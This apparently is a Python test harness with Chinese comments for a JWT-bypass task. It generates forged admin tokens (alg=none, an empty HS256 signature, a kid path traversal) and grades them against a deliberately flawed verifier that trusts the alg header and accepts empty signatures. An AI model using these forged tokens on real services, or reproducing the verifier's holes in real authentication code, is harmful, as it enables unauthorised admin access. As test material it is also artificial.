"""JWT 绕过（基线版）。

判据（机械）：把一个"朴素验签器"（只做 HMAC-SHA256 校验，且信任 header 的 alg）
骗过去 —— 伪造的 payload 必须被它接受。

三条经典路线：
  alg=none        验签器不看 alg，直接跳过校验
  alg 混淆        用公钥当 HMAC 密钥
  kid 注入        通过 kid 指向已知文件/命令
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json


def _b64(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _unb64(s: str) -> bytes:
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def make(header: dict, payload: dict, sig: str = "") -> str:
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}.{sig}"


def generate(n: int = 20) -> list[str]:
    base_pl = {"uid": 1, "role": "admin"}
    seeds = [
        make({"alg": "none", "typ": "JWT"}, base_pl, ""),
        make({"alg": "none"}, base_pl, "x"),
        make({"alg": "HS256", "typ": "JWT"}, base_pl, ""),
        make({"alg": "HS256", "kid": "../../dev/null"}, base_pl, ""),
    ]
    return [seeds[i % len(seeds)] for i in range(n)]


def naive_verify(token: str, secret: bytes = b"server-secret", public_key: bytes = b"server-secret") -> dict | None:
    """朴素验签器（模拟常见错误实现）：
    - 信任 header.alg
    - alg=none 跳过校验
    - HS256 用 secret 校验，但若 sig 为空也放行（常见 bug）
    """
    try:
        h_b64, p_b64, sig = token.split(".")
        header = json.loads(_unb64(h_b64))
        payload = json.loads(_unb64(p_b64))
    except Exception:
        return None
    alg = (header.get("alg") or "").lower()

    if alg == "none":
        return payload

    if alg == "hs256":
        if not sig:
            return payload
        want = hmac.new(secret, f"{h_b64}.{p_b64}".encode(), hashlib.sha256).digest()
        got = _unb64(sig)
        if hmac.compare_digest(want, got):
            return payload
    return None


def forges(token: str) -> bool:
    """JWT 绕过成功 = 验签器接受了它，且 payload 声称 admin。"""
    try:
        got = naive_verify(token)
    except Exception:
        return False
    return bool(got and got.get("role") == "admin")
